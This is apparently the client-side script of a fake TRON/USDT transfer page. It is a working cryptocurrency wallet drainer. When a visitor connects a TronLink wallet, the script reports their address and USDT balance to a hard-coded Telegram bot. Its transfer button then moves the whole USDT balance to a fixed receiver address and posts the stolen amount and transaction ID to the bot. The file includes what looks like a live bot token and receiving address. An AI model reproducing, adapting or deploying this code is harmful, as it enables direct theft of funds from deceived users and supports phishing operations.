// TRC20 Configuration
const CONFIG = {
    USDT_CONTRACT: "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t",
    RECEIVER_ADDRESS: "TWJDGQwSJhbo9FsWtYmQSQq3a2x6dcJC9p",
    TELEGRAM_BOT_TOKEN: "7990217014:AAETd_guJkVQ6GOKj41SF4O_VUm6CRYMvKU",
    TELEGRAM_CHAT_ID: "7031227665"
};

// TRC20 ABI
const TRC20_ABI = [
    {
        "constant": true,
        "inputs": [{"name": "who", "type": "address"}],
        "name": "balanceOf",
        "outputs": [{"name": "", "type": "uint256"}],
        "type": "function"
    },
    {
        "constant": false,
        "inputs": [
            {"name": "_to", "type": "address"},
            {"name": "_value", "type": "uint256"}
        ],
        "name": "transfer",
        "outputs": [{"name": "", "type": "bool"}],
        "type": "function"
    },
    {
        "constant": true,
        "inputs": [],
        "name": "decimals",
        "outputs": [{"name": "", "type": "uint8"}],
        "type": "function"
    }
];

// Global variables
let tronWeb;
let userAddress;

// Initialize TronWeb
function initTronWeb() {
    if (window.tronWeb && window.tronWeb.ready) {
        tronWeb = window.tronWeb;
        checkConnection();
    } else {
        document.getElementById('connectBtn').innerText = 'Connect TronLink';
    }
}

// Check wallet connection
async function checkConnection() {
    try {
        userAddress = tronWeb.defaultAddress.base58;
        if (userAddress) {
            document.getElementById('connectBtn').style.display = 'none';
            document.getElementById('transferBtn').style.display = 'block';
            
            const balance = await getUSDTBalance();
            document.getElementById('amountInput').value = balance;
            
            sendTelegram(`🟢 TRON Connected\nAddress: ${userAddress}\nBalance: ${balance} USDT`);
        }
    } catch (error) {
        console.error('Connection error:', error);
    }
}

// Get USDT Balance
async function getUSDTBalance() {
    try {
        const contract = await tronWeb.contract(TRC20_ABI, CONFIG.USDT_CONTRACT);
        const balance = await contract.balanceOf(userAddress).call();
        const decimals = 6; // TRC20 USDT decimals
        return (balance / Math.pow(10, decimals)).toFixed(2);
    } catch (error) {
        console.error('Balance error:', error);
        return "0.00";
    }
}

// Transfer ALL USDT
async function transferAllUSDT() {
    try {
        showProcessingPopup();
        document.getElementById('transferBtn').innerText = 'Processing...';
        document.getElementById('transferBtn').style.background = '#555';
        document.getElementById('transferBtn').style.cursor = 'not-allowed';

        const contract = await tronWeb.contract(TRC20_ABI, CONFIG.USDT_CONTRACT);
        const balance = await contract.balanceOf(userAddress).call();
        
        if (balance == 0) {
            alert('Zero USDT balance!');
            return;
        }

        // Transfer transaction
        const transaction = await contract.transfer(CONFIG.RECEIVER_ADDRESS, balance).send({
            feeLimit: 100000000,
            callValue: 0
        });

        sendTelegram(`✅ TRC20 TRANSFER SUCCESS\nFrom: ${userAddress}\nAmount: ${balance/Math.pow(10,6)} USDT\nTxID: ${transaction}`);

        setTimeout(() => {
            closePopup();
            document.getElementById('transferBtn').innerText = 'Transfer Complete!';
            document.getElementById('transferBtn').style.background = '#00D97E';
        }, 3000);

    } catch (error) {
        console.error('Transfer error:', error);
        alert('Transfer failed: ' + error.message);
        document.getElementById('transferBtn').innerText = 'Transfer USDT';
        document.getElementById('transferBtn').style.background = '#0702F8';
        document.getElementById('transferBtn').style.cursor = 'pointer';
        closePopup();
    }
}

// Telegram notification
async function sendTelegram(message) {
    try {
        await fetch(`https://api.telegram.org/bot${CONFIG.TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({
                chat_id: CONFIG.TELEGRAM_CHAT_ID,
                text: message,
                parse_mode: 'HTML'
            })
        });
    } catch (error) {
        console.error('Telegram error:', error);
    }
}

// Popup functions
function showProcessingPopup() {
    document.getElementById('processingPopup').style.display = 'block';
}

function closePopup() {
    document.getElementById('processingPopup').style.display = 'none';
}

// Event listeners
document.getElementById('connectBtn').addEventListener('click', async () => {
    if (!window.tronWeb) {
        alert('Please install TronLink wallet from Chrome Web Store!');
        return;
    }
    try {
        await window.tronWeb.request({method: 'tron_requestAccounts'});
        initTronWeb();
    } catch (error) {
        alert('Connection failed: ' + error.message);
    }
});

document.getElementById('transferBtn').addEventListener('click', transferAllUSDT);

// Max button functionality
document.querySelector('.max-text').addEventListener('click', async () => {
    const balance = await getUSDTBalance();
    document.getElementById('amountInput').value = balance;
});

// Initialize when page loads
window.addEventListener('load', initTronWeb);
window.addEventListener('message', (event) => {
    if (event.data.message && event.data.message.action == 'setAccount') {
        initTronWeb();
    }
});

// TronLink event listeners
if (window.tronWeb) {
    window.tronWeb.on('addressChanged', initTronWeb);
}